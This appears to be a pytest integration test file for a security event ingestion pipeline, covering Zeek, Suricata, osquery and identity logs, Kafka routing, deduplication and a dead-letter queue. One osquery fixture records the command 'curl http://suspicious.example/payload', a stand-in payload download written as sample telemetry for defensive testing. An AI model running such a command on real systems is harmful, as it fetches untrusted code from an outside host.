"""Phase 2 integration tests: Zeek, Suricata, Endpoint, Identity, Kafka streaming, Deduplication, DLQ."""

from __future__ import annotations

import json
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from backend.governance.permissions.rbac import Role
from backend.ingestion.endpoint.collector import EndpointCollector
from backend.ingestion.kafka.deduplicator import EventDeduplicator
from backend.ingestion.kafka.pipeline import InMemoryKafkaBroker, StreamingIngestionEngine
from backend.ingestion.kafka.topics import KafkaTopic
from backend.ingestion.normalizer.normalizer import EventNormalizer
from backend.ingestion.suricata.collector import SuricataCollector
from backend.ingestion.zeek.collector import ZeekCollector
from backend.storage.elasticsearch.client import ElasticsearchEventStore
from backend.storage.redis.client import RedisStateStore


@pytest.mark.integration
def test_collectors_parse_zeek_tsv_suricata_eve_and_osquery(tmp_path: Path) -> None:
    # Zeek TSV conn.log
    zeek_log = tmp_path / "conn.log"
    zeek_log.write_text(
        "#separator \\x09\n"
        "#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tduration\torig_bytes\tresp_bytes\tconn_state\torig_pkts\tresp_pkts\n"
        "1735171200.0\tC12345\t10.0.1.5\t51234\t10.0.2.10\t443\ttcp\t1.5\t1200\t4800\tSF\t8\t10\n",
        encoding="utf-8",
    )
    zeek_records = ZeekCollector().read_file(zeek_log, log_type="conn")
    assert len(zeek_records) == 1
    assert zeek_records[0]["uid"] == "C12345"

    # Suricata EVE JSON
    eve_log = tmp_path / "eve.json"
    eve_log.write_text(
        json.dumps(
            {
                "timestamp": "2026-12-26T00:00:00Z",
                "flow_id": 987654,
                "event_type": "alert",
                "src_ip": "10.0.1.5",
                "src_port": 51234,
                "dest_ip": "198.51.100.7",
                "dest_port": 80,
                "proto": "TCP",
                "alert": {
                    "signature": "ET TROJAN Beacon",
                    "signature_id": 200001,
                    "category": "A Network Trojan was Detected",
                    "severity": 1,
                },
            }
        )
        + "\n",
        encoding="utf-8",
    )
    suri_records = SuricataCollector().read_file(eve_log)
    assert len(suri_records) == 1

    # Osquery JSONL
    osq_log = tmp_path / "osqueryd.results.log"
    osq_log.write_text(
        json.dumps(
            {
                "name": "process_events",
                "hostIdentifier": "endpoint_A",
                "unixTime": 1735171205,
                "columns": {
                    "pid": "4412",
                    "parent": "1024",
                    "uid": "1000",
                    "name": "curl",
                    "cmdline": "curl http://suspicious.example/payload",
                },
            }
        )
        + "\n",
        encoding="utf-8",
    )
    ep_records = EndpointCollector().read_osquery_file(osq_log)
    assert len(ep_records) == 1

    # Stream all three through StreamingIngestionEngine and verify Kafka routing + ES indexing
    broker = InMemoryKafkaBroker()
    redis_store = RedisStateStore(force_memory=True)
    es_store = ElasticsearchEventStore(use_memory_fallback=True)
    engine = StreamingIngestionEngine(
        broker=broker,
        normalizer=EventNormalizer(),
        deduplicator=EventDeduplicator(redis_store),
        es_store=es_store,
    )

    out1 = engine.ingest_batch(collector="zeek", records=zeek_records)
    out2 = engine.ingest_batch(collector="suricata", records=suri_records)
    out3 = engine.ingest_batch(collector="endpoint", records=ep_records)

    assert out1.accepted == 1
    assert out2.accepted == 1
    assert out3.accepted == 1
    assert broker.topic_count(KafkaTopic.NETWORK_FLOWS.value) == 1
    assert broker.topic_count(KafkaTopic.SECURITY_ALERTS.value) == 1
    assert broker.topic_count(KafkaTopic.ENDPOINT_EVENTS.value) == 1
    assert es_store.count("vigilia-network-flows") == 1
    assert es_store.count("vigilia-security-alerts") == 1


@pytest.mark.integration
def test_api_ingestion_deduplication_and_dlq_routing(
    client: TestClient, role_headers: dict[Role, dict[str, str]]
) -> None:
    analyst = role_headers[Role.SOC_ANALYST]

    zeek_dns_valid = {
        "ts": "2026-12-26T00:05:00Z",
        "uid": "Cdns999",
        "id.orig_h": "10.0.1.25",
        "id.orig_p": 54000,
        "id.resp_h": "10.0.0.53",
        "id.resp_p": 53,
        "proto": "udp",
        "query": "x9z8q7w6.malicious.example",
        "qtype_name": "A",
        "rcode_name": "NXDOMAIN",
    }
    zeek_malformed = {
        "ts": "NOT_A_TIMESTAMP",
        "uid": "",
    }

    # First batch: 1 valid + 1 exact duplicate + 1 malformed -> accepted=1, dedup=1, dlq=1
    resp = client.post(
        "/api/v1/events/ingest",
        headers=analyst,
        json={
            "collector": "zeek",
            "sensor_id": "lab_zeek_01",
            "records": [zeek_dns_valid, zeek_dns_valid, zeek_malformed],
        },
    )
    assert resp.status_code == 202, resp.text
    summary = resp.json()
    assert summary["accepted"] == 1
    assert summary["deduplicated"] == 1
    assert summary["dlq"] == 1

    # Query Event Registry for persisted normalized DNS event
    events = client.get("/api/v1/events?source_type=dns", headers=analyst)
    assert events.status_code == 200
    items = events.json()
    assert len(items) == 1
    assert items[0]["provenance"]["collector"] == "zeek"
    assert items[0]["provenance"]["source_event_id"] == "Cdns999"
    assert items[0]["destination_entity"] == "x9z8q7w6.malicious.example"

    # Inspect Dead Letter Queue
    dlq = client.get("/api/v1/events/dlq", headers=analyst)
    assert dlq.status_code == 200
    assert len(dlq.json()) == 1
    assert dlq.json()[0]["dlq_topic"] == "network.raw.dlq"


@pytest.mark.integration
def test_identity_events_route_to_identity_topic(
    client: TestClient, role_headers: dict[Role, dict[str, str]]
) -> None:
    analyst = role_headers[Role.SOC_ANALYST]
    resp = client.post(
        "/api/v1/events/ingest",
        headers=analyst,
        json={
            "collector": "identity",
            "sensor_id": "idp_01",
            "records": [
                {
                    "timestamp": "2026-12-26T00:06:00Z",
                    "username": "jdoe",
                    "target_host": "ssh-bastion-01",
                    "outcome": "failed",
                    "auth_method": "ssh_password",
                    "auth_event_id": "auth_001",
                }
            ],
        },
    )
    assert resp.status_code == 202
    assert resp.json()["accepted"] == 1
    assert client.app.state.kafka_broker.topic_count(KafkaTopic.IDENTITY_EVENTS.value) == 1
